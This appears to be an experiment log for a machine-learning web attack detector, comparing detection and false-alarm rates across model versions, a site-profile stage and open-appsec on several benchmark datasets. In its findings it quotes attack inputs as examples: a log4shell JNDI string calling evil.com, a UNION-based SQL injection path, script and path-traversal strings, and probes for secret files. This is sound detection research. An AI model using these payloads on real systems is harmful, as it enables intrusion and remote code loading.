15,000 injected attack requests, 15,000 "hard" attack requests (appended to an existing parameter
value), 275 contaminated learning requests (0.5%). 5 seed models of v6. Seed 2026 without stage 2:
false alarms 2.08%, detection 98.85% (attack) and 80.80% (hard attack); the rules add no false
alarm here. (The study script counts 2.07%: it reads the scores as stored in `table.npz` in
float32, and this rounding moves 8 requests near the threshold, 1,137 against 1,145 alarms.)

Seed 2026, a selection of the 400 combinations (detection losses in points; "without top 2" = the
false-alarm cut after removing the 2 sites with the most lowered alarms, range over 5 seeds in
brackets; the last column counts the seeds that pass conditions 2 and 3):

| Combination | False alarms | Cut | Cut without top 2 | Loss, attack | Loss, hard | Loss, contaminated | Seeds 2+3 |
|---|---|---|---|---|---|---|---|
| M1 k=1 cap +1 | 0.70% | 67% | 16% (7–16%) | 0.02 | 0.29 | 0.02 | 5/5 |
| M1 k=3 cap +1 | 0.74% | 65% | 12% (5–12%) | 0.02 | 0.28 | 0.02 | 5/5 |
| M1 k=10 cap +1 | 0.78% | 63% | 7% (0–7%) | 0.02 | 0.28 | 0.02 | 5/5 |
| M1 k=3 cap +0.5 | 0.80% | 61% | 3% (1–6%) | 0.02 | 0.27 | 0.02 | 5/5 |
| M2 k=3 cap +1 | 0.87% | 58% | 10% (5–10%) | 0.01 | 0.26 | 0.01 | 5/5 |
| M3 k=3 cap +1 | 0.70% | 66% | 15% (7–15%) | 0.06 | 0.37 | 0.06 | 5/5 |
| M3 k=1 cap +2 | 0.65% | 69% | 22% (10–22%) | 0.17 | 0.53 | 0.17 | 5/5 |
| M4 k=3 cap +1 | 0.72% | 65% | 13% (5–13%) | 0.03 | 0.29 | 0.03 | 5/5 |
| M5 k=3 cap +1 | 0.84% | 60% | 13% (5–13%) | 0.01 | 0.28 | 0.01 | 5/5 |
| M3 k=1 no cap | 0.63% | 70% | 24% (13–24%) | 0.34 | 0.65 | 3.45 | 0/5 |
| M4 k=1 no cap | 0.63% | 70% | 24% (12–24%) | 0.17 | 0.31 | 9.79 | 0/5 |

**Decision: no shadow-mode candidate.** No combination passes condition 1 (a cut of at least 1/3,
and at least 1/4 without the 2 largest-gain sites): the cut without the top 2 sites is at most
24%. About half of all false alarms are one consent cookie (`eupubconsent-v2`) of one site, and
only 0–4% of the lowered alarms (seed 2026) had a value not seen exactly in learning: the profile
remembers repeated values, it does not generalize. Time: 25 minutes for the grid, 9 minutes for
the data.

Simulation (seed 2026, cap +1, C = 20/50/200 simulated clients per site, `site-profile-sim-v1`):
the cut stays 60–65% with client counting. Poisoning (111–117 targets, attacks that score at or
below the cap): M1 hides no target with fewer than k attacker clients and all targets with k or
more; M3 (k = 3) hides 2 and 6 of 111 with 1 and 2 attacker clients, M4 (k = 3) 1 of 115 with 2,
because they add the attacker's n-grams or scores to those of normal clients. Details in
[site profile](site-profile.md#simulated-sources-and-poisoning).

Test sets (reporting only, M3 k = 1 cap +2, not a candidate; `site-profile-testsets-v1`):
stage 2 removes false alarms on ECML (12.0% → 9.6%) and ATRDF (0.51% → 0%), but loses detection
on every set: CSIC −2.1, ECML −0.5, ModSec-WP −2.0, ATRDF −5.0 (−1.5 when it learns only normal
requests), SR-BH −15.1 points (−13.9). CSIC "add an alarm" mode (F0/F3 from
`normalTrafficTraining`): detection 28.7% → 96.7%, false alarms 0.02% → 11.2%; optimistic
(synthetic set) and too many false alarms for use.

Why SR-BH loses 14 points (`site-profile-testsets-explain-v1`): stage 2 hides 2,162 attack
requests, almost all SQL injection in the URL path; only 30 of the 2,177 high values were seen
exactly in learning. The cause is M3: the known short n-grams of the site's paths (`/`, space, `)`,
`'`, `null`, `php`) carry a median 41% of the positive score, and without them the median score
falls from 2.81 to −0.40 (threshold 1.22), because M3 keeps the negative pieces of the normal part
of the path. Details in [site profile](site-profile.md#test-sets-reporting-only).

open-appsec learning on the same data (step 6, reporting only; `site-profile-openappsec-v1`): a
fresh stack received the evaluation halves (55,054 normal) and 4,883 + 5,000 attack and hard attack
requests (delivered in both phases), learned from the learning halves for 45 minutes (487,363
requests, 12 simulated client ids per site, interval 5 minutes instead of 120, remote sync off),
and received the same requests again. Stage 2 learned from the same halves with the same ids.

| System | False alarms | Attack | Hard attack |
|---|---|---|---|
| open-appsec before learning, Medium+ / High+ | 96.9% / 26.5% | 99.9% / 93.8% | 99.9% / 89.1% |
| open-appsec after learning, Medium+ / High+ | 18.8% / 14.0% | 94.4% / 92.2% | 88.7% / 87.3% |
| Ours, stage 1 | 2.07% | 99.0% | 79.9% |
| Ours, stage 2 M1 / M3 (k = 3, cap + 1) | 0.74% / 0.71% | 99.0% / 99.0% | 79.7% / 79.6% |

The learning of open-appsec removes 47% of its High+ false alarms (81% at Medium+) and costs
1.6–1.8 points of High+ detection (5.5–11.2 at Medium+). Its gain is spread over many sites, but
14.0% false alarms stay at High+, 19 times stage 2. Stage 2 cuts 64–66% at a cost of about
0.3 points on hard attacks. Hard attacks stay our weak point (79.9% against 87.3%). The simulated
ids make the source counts easy for both systems. The automatic log check of the "after" replay
said False by a fault in the check (a blank first line); all canaries were logged and no events
were lost. Details in
[site profile](site-profile.md#open-appsec-learning-on-the-same-data-step-6-reporting-only).

## Site profile, final configuration

On 12 December 2026. Script `scripts/site_profile_final.py`, output `site-profile-final-v1`; full
text in [site profile](site-profile.md#final-configuration). Configuration fixed before the run
(v2 design rules): `M2x k=3 cap=+1.0` = exact values per (site, path template, location, name),
known from at least 3 different clients, cap = threshold + 1, rule alarms never lowered. Units =
requests, 5 seed models of v6, the 80 validation sites.

| | Mean of 5 seeds (lowest–highest) |
|---|---|
| False alarms before | 2.13% (2.08–2.22) |
| False alarms after | 0.88% (0.81–1.02) |
| Cut | 58.8% (54.0–61.1) |
| Cut without the 2 top sites | 7.5% (4.5–10.4) |
| Attack detection loss | 0.01 points |
| Hard-attack detection loss | 0.27 points (0.23–0.30) |
| Loss with contaminated learning | 0.01 points |

Simulated clients (seed 2026): cut 57–58% for C = 20, 50, 200. Poisoning: 0 of 118 attacks
hidden by 1 or 2 attacker clients, all 118 by 5 or more. The component `SiteProfile` gives the
same result as the vectorized code (708 lowered of 85,054, 0 differences). Not part of the main
system (the gain is one site's cookies; see the site profile document). Time: 10.5 minutes.

Test sets (reporting only, `site-profile-final-testsets-v1`): no change on CSIC, ECML and ATRDF;
ModSec-WP 89.2% / 0.45% → 89.0% / 0.39%; SR-BH X-WAD 70.4% / 0.17% → 70.2% / 0.16% when it learns
from all requests (no change from normal-labeled requests only). M3 in v2 lost up to 15 points;
exact values lose at most 0.19, but they also remove almost no test-set false alarm.
## Plan B: the TUNA hand-feature model joined with v6

Run on 13 December 2026 with `scripts/tuna_combo.py`; numbers from
`data/processed/model/tuna-combo-v6/manifest.json` (5 seeds, means). The idea comes from the TUNA
branch (phase 6b): average the score of the linear n-gram model with the score of a gradient
boosting model on 78 hand-made features. The features are Tuna's (`scripts/hand_features_tuna.py`,
ported from the TUNA branch, commit `a51f9d7`; only the text decoding, the location codes and the
missing linear column differ). See [the TUNA and EFE comparison](tuna-efe-comparison.md).

- Training: Tuna's method on the v6 training rows (1,806,856 fields, 208,142 attacks; the same
  labels and sample weights as v6), Tuna's options (up to 1,000 rounds, early stopping on 10%,
  20 rounds without gain, the location as a category).
- Grid (Tuna's 8 settings), seed 2026, validation only: highest detection of the join at 0.1%
  of the untouched validation requests. Chosen: learning rate 0.1, 127 leaves, L2 1 (99.35%).
  The 5 seed models stopped after 513 to 587 rounds.
- Joins (the ones of `combine_scores.py`): mean of the two log-odds (Tuna's join), mean of the two
  probabilities, both above their own thresholds ("and"), mean of the two request probabilities.
  Thresholds: method distinct, 1% of the untouched validation requests, option C.
- Decision rule (written before the run): a join is kept when it is not clearly worse than v6
  alone on validation and injected-test detection and false alarms (model scores); clear = at
  least 4 of 5 seeds have the sign of the mean and |mean| > the spread of the 5 seeds of
  `seeds-v6`.
- Check: v6 alone in this run gives the numbers of `seeds-v6` (0 different values).

Decision: no join is kept. The three averages make the injected-test false alarms clearly
worse (model scores: mean of the log-odds 0.41% → 1.57%, 5 of 5 seeds); "and" makes detection
clearly worse. v6 + rules stays the main system. The group presents the joint model as the
shared experiment, with the numbers below.

Main system form (model OR path rule OR deserialization rule), detection / false alarms, means of
5 seeds; the injected-test row also gives the model alone:

| Set | v6 + rules | TUNA model + rules | Join (mean log-odds) + rules |
|---|---|---|---|
| Validation | 98.75% / 2.01% | 96.47% / 0.17% | 99.42% / 0.20% |
| Injected test | 99.09% / 1.67% | 96.82% / 1.55% | 99.70% / 1.65% |
| Injected test, model alone | 99.09% / 0.41% | 96.82% / 1.48% | 99.70% / 1.57% |
| CSIC 2010 | 28.07% / 0.03% | 25.03% / 0.00% | 26.81% / 0.00% |
| SR-BH 2020 (original labels) | 56.93% / 7.58% | 68.55% / 9.97% | 73.43% / 11.22% |
| SR-BH 2020 (X-WAD) | 50.28% / 0.47% | 61.09% / 0.98% | 65.91% / 1.15% |
| ECML/PKDD 2007 | 92.15% / 13.15% | 82.60% / 6.74% | 97.45% / 21.67% |
| ModSec-WP | 92.82% / 0.37% | 82.07% / 0.74% | 85.90% / 4.25% |
| ATRDF | 66.28% / 1.37% | 72.29% / 0.00% | 79.31% / 0.00% |
| ModSecurity logs (attacks only) | 92.19% | 90.15% | 91.81% |

ROC AUC (model alone), v6 → join: ECML 0.964 → 0.980, ATRDF 0.868 → 0.928, SR-BH X-WAD
0.951 → 0.975, ModSec-WP 0.984 → 0.987, CSIC 0.746 → 0.691.

Findings:

- The join finds clearly more attacks on SR-BH (+16.5 points with rules; +15.6 with the X-WAD labels), ATRDF
  (+13.0, and its ATRDF false alarms fall from 1.37% to 0%) and ECML (+5.3). On the ModSecurity
  logs the model alone gains 37.5 points, but with the rules the logs are level, because the path
  rule already catches those probes. CSIC is level.
- It raises more false alarms on websites it has not seen: the injected test (model alone 0.41% →
  1.57%), ECML (13.15% → 21.67%), SR-BH (7.58% → 11.22%; X-WAD 0.47% → 1.15%) and ModSec-WP
  (0.37% → 4.25%, with 6.9 points less detection). With the rules the injected-test false alarms
  are level (1.67% against 1.65%), so most of the extra alarms of the join are requests that the
  rules already flag.
- Validation shows the opposite (false alarms 2.01% → 0.20%). The 80 validation sites do not show
  the problem; the 81 injected-test sites do. This is what the injected-test guard is for.
- This is the pattern of TUNA phase 6: the join ranks attacks better (higher AUC on four of five
  sets), but its fixed threshold does not carry over to new websites, because the hand features
  read some normal values of new sites as attack-like. A threshold per site is the remaining way
  to use it. (Note of 14 December: the site profile of TUNA phase 6d was the other candidate, but
  Tuna's later test on 535 unseen sites gave it 4.5% false alarms after a full learning period,
  against 1.8% for 6b with each site's own threshold. See Section 4.4 of the group report.)

## v3 findings

1. **`http://` is the problem, not URLs.** 383 of 400 sampled SR-BH false alarms (X-WAD
   labels) are still the cookie `comment_author_url_<hash>=http://www.example.com` (3.95).
   `https://www.example.com/` gets −1.48. Today's traffic uses `https://`; open-redirect and
   file-inclusion payloads often use `http://`.
2. **A long normal part hides a short payload.** The ATRDF log4shell values look like
   `document${jndi:ldaphttps://<host>/uploads/<hash>.exe}` in `Sec-Fetch-Dest`. The payload
   alone (`${jndi:ldap://evil.com/a}`) gets 4.55 (v2 1.84), but the ATRDF value gets −3.42: the
   many n-grams of the URL look normal, and the row is scaled to length 1, so the few `${jndi:`
   n-grams count little. Option C finds 1.7% of the ATRDF log4shell requests.
3. **ECML false alarms rose to 11.8%** (`baseline-v3`, option C, whole test set), because the thresholds are lower. Most come
   from synthetic ECML headers: `Cookie2: $Version="2"` (97 of 400 sampled false
   alarms; 2.62, v2 0.96) and `Pragma` or `Cache-Control` values with quotes, such as `6='u'`.
   ECML normal values are random strings (finding 9 of v2).
4. **The ATRDF pickle cookies stay invisible** (change 8).
5. **The path rule matches random ECML paths.** Its `db-dump` pattern matched 908 normal and
   383 attack ECML requests (2.6% false alarms). On SR-BH it matched 356 requests with the
   normal label (backup files, `.git`, config backups). Some of them may be scanner requests
   that kept the normal label (finding 3 of v2).

## Problems during the v3 run

- **Out of memory.** The first v3 training (4 December, 02:28) stopped responding after pass 1.
  The 4 worker processes started with "fork" after the data was loaded. Python touches its
  objects, so each worker slowly made its own copy of the main process memory (1.5–2.6 GB
  each). RAM (7.9 GB) and swap (2 GB) became full. The machine swapped for 11 hours, until the
  kernel killed the training.
- **Fix.** `ParallelTransform` now starts its workers with "forkserver", so a worker does not
  copy the caller. The results do not change. Long steps run with a memory limit (see the
  README).
- **base64 tokens in a random order.** `base64_text` took the 3 longest base64 tokens of a value
  from a Python set. Strings of the same length have no fixed order in a set (the hash of a
  string changes in each process), so two builds gave different fields (37,957 against 37,943
  decoded fields). Now equal lengths are sorted as text, and a test checks it. The training set
  and the model were made again after the fix.
- **Time and memory** (memory limit 6.2 GB): building the training set 9.5 minutes, 6.2 GB;
  training 22 minutes, 6.2 GB of RAM and 1.3 GB of swap; evaluation 7 minutes, 2.3 GB.

## v2 summary (option B)

| Test set | Detection | False alarms | AUC | At 1% on the set |
|---|---|---|---|---|
| Injected test (81 open-appsec sites) | 98.5% | 0.25% | 0.999 | – |
| ModSec-WP | 80.3% | 0.09% | 0.981 | 84.4% |
| ECML/PKDD 2007 | 87.7% | 6.8% | 0.940 | 68.1% |
| SR-BH 2020, X-WAD labels | 72.6% | 3.9% | 0.873 | 39.1% |
| SR-BH 2020, original labels | 74.2% | 19.1% | 0.820 | 12.1% |
| ATRDF | 34.2% | 0.01% | 0.747 | 34.6% |
| CSIC 2010 | 19.1% | 0.02% | 0.606 | 21.2% |
| ModSecurity logs (attacks only, body logged) | 14.9% | – | – | – |

For comparison, the TUNA baseline gave 18.5% on CSIC (AUC 0.61) and 56.2% on ECML (AUC 0.93),
both at 1% on the set.

## v1 against v2

Option B. The changes from v1 to v2 are in the [model plan](model-plan.md#versions).

| Test set | v1 detection | v1 false alarms | v1 AUC | v2 detection | v2 false alarms | v2 AUC |
|---|---|---|---|---|---|---|
| Injected test | 90.6% | 0.87% | 0.992 | 98.5% | 0.25% | 0.999 |
| ModSec-WP | 74.2% | 0.05% | 0.975 | 80.3% | 0.09% | 0.981 |
| ECML/PKDD 2007 | 65.2% | 3.6% | 0.885 | 87.7% | 6.8% | 0.940 |
| SR-BH 2020, X-WAD | 8.9% | 0.1% | 0.281 | 72.6% | 3.9% | 0.873 |
| ATRDF | 26.6% | 0% | 0.703 | 34.2% | 0.01% | 0.747 |
| CSIC 2010 | 8.5% | 0% | 0.602 | 19.1% | 0.02% | 0.606 |
| ModSecurity logs | 5.0% | – | – | 14.9% | – | – |

The thresholds: v1 4.26 (A and B); v2 1.94 (A and B) and 2.99 (C).

## Header options (v2)

| Test set | A detection / false alarms | B detection / false alarms | C detection / false alarms |
|---|---|---|---|
| Injected test | 96.8% / 0.25% | 98.5% / 0.25% | 96.5% / 0.09% |
| ECML/PKDD 2007 | 87.7% / 6.6% | 87.7% / 6.8% | 85.5% / 3.6% |
| SR-BH 2020, X-WAD | 72.5% / 3.9% | 72.6% / 3.9% | 33.2% / 0.17% |
| ATRDF | 34.2% / 0% | 34.2% / 0.01% | 32.7% / 0% |
| ModSecurity logs | 14.9% | 14.9% | 8.3% |

Option C is worse now, for a reason that can be fixed (finding 4 below).

## Per attack type (v2, option B)

| Test set | Good | Weak |
|---|---|---|
| SR-BH (X-WAD) | path-traversal 93.7%, cmdi 91.0%, sqli 89.1%, crlf 82.3% | other 15.5%; X-WAD rows 67.4% |
| ECML/PKDD | xss 95.5%, xpathi 95.1%, ldapi 94.7%, ssi 87.1%, path-traversal 86.0%, sqli 84.9% | cmdi 72.4% |
| ModSec-WP | sqli 95.4%, path-traversal 95.8%, xss 82.9% | cmdi 31.9%, other 0% |
| ATRDF | path-traversal 100% | sqli 50.3%, xss 50.0%, cmdi 46.9%, log4shell 0%, crlf 0%, other 0% |
| ModSecurity logs | sqli 89.1%, path-traversal 74.5%, xss 72.7% | cmdi 24.3%, other (file probes) 9.2% |

## Findings (v2)

1. **Short values caused false alarms in v1.** The value `/` (cookie `_landing_page=/`) and
   `=` got high scores. v2 does not score values with fewer than 3 characters, the same rule
   as for the attack values.
2. **`+` in the path hid SQL injection.** The splitter does not form-decode the path, so SR-BH
   attacks such as `/blog/index.php/registration%29+UNION+ALL+select+NULL+--+` reached the
   model as `+union+all+select+`. v2 changes `+` to a space. SR-BH sqli went from about 5% to
   89%.
3. **Many SR-BH "normal" rows are attacks.** Normal paths with false alarms contain
   `<script>alert(1)`, `/etc/passwd` and `..%2F..%2F`. With the X-WAD labels, the false
   alarms go from 19.1% to 3.9%. Use the X-WAD result as the SR-BH result.
4. **One common value can set the threshold.** The threshold is the score of the request at
   the 99th percentile. When one value is in many requests, its score becomes the threshold:
   - Option C: the header `Accept: */*` gets 2.99, because `/*` and `*/` look like SQL
     comments. It is in almost every request.
   - Options A and B: one consent cookie (`eupubconsent-v2`) of one validation site, in 151
     requests, gets 1.94. This threshold is too low for other sites.
5. **URLs in values look like attacks.** In SR-BH, the WordPress cookie
   `comment_author_url_<hash>=http://www.example.com` gets 2.33, above the threshold of 1.94.
   It causes 15,043 of the SR-BH false alarms. Open-redirect and file-inclusion payloads are
   URLs, and the model learned that a URL is suspect.
6. **ATRDF has attacks that this design cannot see:**
   - Cookie injection (13,954 "other"): the payload is a Python pickle in base64
     (`gASV...`). The model sees only base64 text.
   - log4shell (6,862): the payload `${jndi:...}` is in `Sec-Fetch-Dest`,
     `Sec-Fetch-Site` and `Accept-Encoding`. Options A and B do not score these headers, and
     option C has a high threshold (finding 4).
   - Log forging (crlf, 7,142): `val=8567%0ASIGNOUT: user Esther`. A new line and normal
     words, with no attack signs.
7. **The ModSecurity logs are mostly file probes.** 50,613 of the attacks are requests for
   files such as `/.env` and `/.git/config`. They contain no payload. A value model cannot find
   them; a list of sensitive paths can.
8. **CSIC stays low (AUC 0.61).** Many CSIC "attacks" are bad values with no attack text, for
   example a letter in a postal code. This is the same result as TUNA. Only a model that knows
   the normal values of each parameter can find them (see the `CSIC2010` branch idea).
9. **ECML has 6.8% false alarms.** ECML normal values are random synthetic strings, which do
   not look like real traffic.
10. **The injection controls passed.** Swap requests got 0.6% false alarms and untouched
    requests 0.45% (option B, validation). So the model did not learn the injection itself.

## The v3 candidates of v2

| # | Change | For v2 finding | Status |
|---|---|---|---|
| 1 | Set the threshold so that one value cannot set it | 4 | Done in v3 (distinct threshold) |
| 2 | More weight for common normal values, more passes, a tuned `alpha` (on validation only) | 4, 5 | Done in v3 (grid) |
| 3 | Normal URL values in training | 5 | Done in v3, no effect: the problem is `http://` (v3 finding 1) |
| 4 | Decode base64 values and score the decoded text too | 6 | Done in v3, no gain: no deserialization payloads in training |
| 5 | A rule list for sensitive paths, reported apart from the model | 7 | Done in v3 |
| 6 | A stronger model | all | Not done |

## Open problems after v3

| Problem | Where | Measured |
|---|---|---|
| False alarms on random synthetic values and headers | ECML | 11.8% (`baseline-v3`, option C; the mean of the 5 seeds is 11.11%). After step B1 (header values), no seed has the `Cookie2: $Version` false alarms (v3: 3 of 5 seeds; both fixes: 2 of 5), but the rate did not fall measurably |
| `http://` URL values look like attacks | SR-BH | 383 of 400 sampled false alarms. Fixed in [step B1](#step-b1-http-urls-and-standard-header-values): SR-BH X-WAD false alarms 3.90% → 0.31%; about half of the v3 SR-BH detection came from this cookie |
| A short payload inside a long normal value | ATRDF log4shell | 1.7% found |
| No deserialization payloads in training | ATRDF cookies ("other") | 0% found |
| The decoding-pass feature does not mark double encoding as suspect | Validation | `%2F` cookie false alarms |
| The path rule pattern `db-dump` matches random paths | ECML | 2.6% false alarms |
| Bad values with no attack text | CSIC | AUC 0.610 |
| Test results change between training runs | All test sets | ModSec-WP 82.5% or 91.9%. 5 seeds of v3: ModSecurity logs 17.1–31.1%, ATRDF 34.3–37.7% (see [seed runs](#seed-runs)) |
